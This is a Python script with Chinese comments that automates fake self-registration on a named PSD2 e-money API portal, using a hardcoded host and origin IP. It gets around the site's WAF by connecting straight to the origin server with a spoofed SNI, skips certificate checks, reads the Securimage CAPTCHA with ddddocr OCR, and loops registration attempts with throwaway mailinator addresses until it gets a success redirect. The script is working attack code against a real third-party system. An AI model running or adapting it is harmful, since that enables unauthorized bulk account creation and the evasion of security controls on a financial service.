#!/usr/bin/env python3
# Axway/Sopra API Portal (Joomla4 + com_apiportal) 公开自助注册 + Securimage 验证码 OCR 绕过
# 用法: python3 axway_apiportal_reg_captcha_bypass.py [uniq] [attempts]
# 前置: pip install ddddocr（含 onnxruntime）
#
# 关键点:
#  - 若域名侧有 WAF(403)，直连源站 IP，并把 TLS SNI 设为业务域名（下面 ip/host 两个变量）
#  - Securimage 验证码接口 = /securimage/securimage_display.php?id=<captcha_id>，需带注册页会话 cookie
#  - 成功判据 = 303 See Other -> /sign-in
import socket, ssl, re, urllib.parse, sys, time
import ddddocr

ip   = "52.18.213.225"                      # 源站 IP（改）
host = "portal.psd2.emoney.pagonxt.com"     # 业务域名 / SNI / Host（改）
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36"

ocr = ddddocr.DdddOcr(show_ad=False)

def raw(req, timeout=25):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    s = socket.create_connection((ip, 443), timeout=timeout)
    ss = ctx.wrap_socket(s, server_hostname=host)   # SNI = 业务域名，绕 WAF
    ss.sendall(req)
    d = b""
    while True:
        try:
            c = ss.recv(65535)
        except Exception:
            break
        if not c:
            break
        d += c
    ss.close()
    return d

def dechunk(b):
    out = b""
    while True:
        i = b.find(b"\r\n")
        if i < 0:
            break
        try:
            sz = int(b[:i].split(b";")[0], 16)
        except Exception:
            break
        if sz == 0:
            break
        out += b[i + 2:i + 2 + sz]
        b = b[i + 2 + sz + 2:]
    return out

def split(D):
    h, b = D.split(b"\r\n\r\n", 1)
    if b"chunked" in h.lower():
        b = dechunk(b)
    return h, b

def get(path, ck={}):
    cs = "; ".join(f"{k}={v}" for k, v in ck.items())
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {UA}\r\n"
           f"Accept: */*\r\nCookie: {cs}\r\nConnection: close\r\n\r\n")
    return raw(req.encode())

def post(path, fields, ck={}):
    cs = "; ".join(f"{k}={v}" for k, v in ck.items())
    b = urllib.parse.urlencode(fields).encode()
    h = (f"POST {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: {UA}\r\nAccept: */*\r\n"
         f"Content-Type: application/x-www-form-urlencoded\r\nCookie: {cs}\r\n"
         f"Referer: https://{host}/registration\r\nContent-Length: {len(b)}\r\nConnection: close\r\n\r\n")
    return raw(h.encode() + b)

def cookies(D):
    d = {}
    for m in re.finditer(rb'set-cookie:\s*([^=;]+)=([^;]+)', D, re.I):
        d[m.group(1).decode()] = m.group(2).decode()
    return d

def msgs(body):
    out = []
    for m in re.finditer(r'<h4 class="alert-heading">([^<]*)</h4>(.*?)</div>', body, re.S):
        out.append((m.group(1).strip(), re.sub(r'<[^>]+>', '', m.group(2)).strip()[:200]))
    return out

uniq = sys.argv[1] if len(sys.argv) > 1 else str(int(time.time()))
attempts = int(sys.argv[2]) if len(sys.argv) > 2 else 6

for attempt in range(attempts):
    D = get("/registration")
    ck = cookies(D)
    _, body = split(D)
    body = body.decode('utf-8', 'replace')

    csrf = re.search(r'name="([0-9a-f]{32})" value="1"', body)
    cpid = re.search(r'id="captcha_id" name="captcha_id" value="([^"]+)"', body)
    ts   = re.search(r'name="form_timestamp" value="(\d+)"', body)
    if not (csrf and cpid and ts):
        print("no csrf / captcha_id / form_timestamp —— 页面结构变了或未取到注册页")
        break

    Img = get(f"/securimage/securimage_display.php?id={cpid.group(1)}", ck)
    _, ib = split(Img)
    code = ocr.classification(ib).replace(" ", "")

    fields = {
        "apidata[name]": "QA Tester",
        "apidata[email]": f"qa{uniq}{attempt}@mailinator.com",
        "password": "Str0ngP@ssw0rd!x",
        "confirm_password": "Str0ngP@ssw0rd!x",
        "apidata[token]": "",                      # Organization code (optional)
        "captcha_code": code,
        "captcha_id": cpid.group(1),
        csrf.group(1): "1",
        "apidata[TermsAndConditionsAccepted]": "1",
        "apidata[PrivacyPolicyAccepted]": "1",
        "form_timestamp": ts.group(1),
    }
    R = post("/index.php?option=com_apiportal&task=registration.submit", fields, ck)
    st = R.split(b"\r\n", 1)[0].decode()
    _, rb = split(R)
    rb = rb.decode('utf-8', 'replace')
    print(f"[{attempt}] captcha={code!r} status={st}")
    for hd, ms in msgs(rb):
        print("   MSG", hd, ":", ms)

    if "303" in st or "see other" in st.lower():
        loc = re.search(r'location:\s*(\S+)', R.decode('utf-8', 'replace'), re.I)
        print("   >>> SUCCESS, location:", loc.group(1) if loc else "?")
        open("reg_result.html", "wb").write(R)
        break
    time.sleep(1)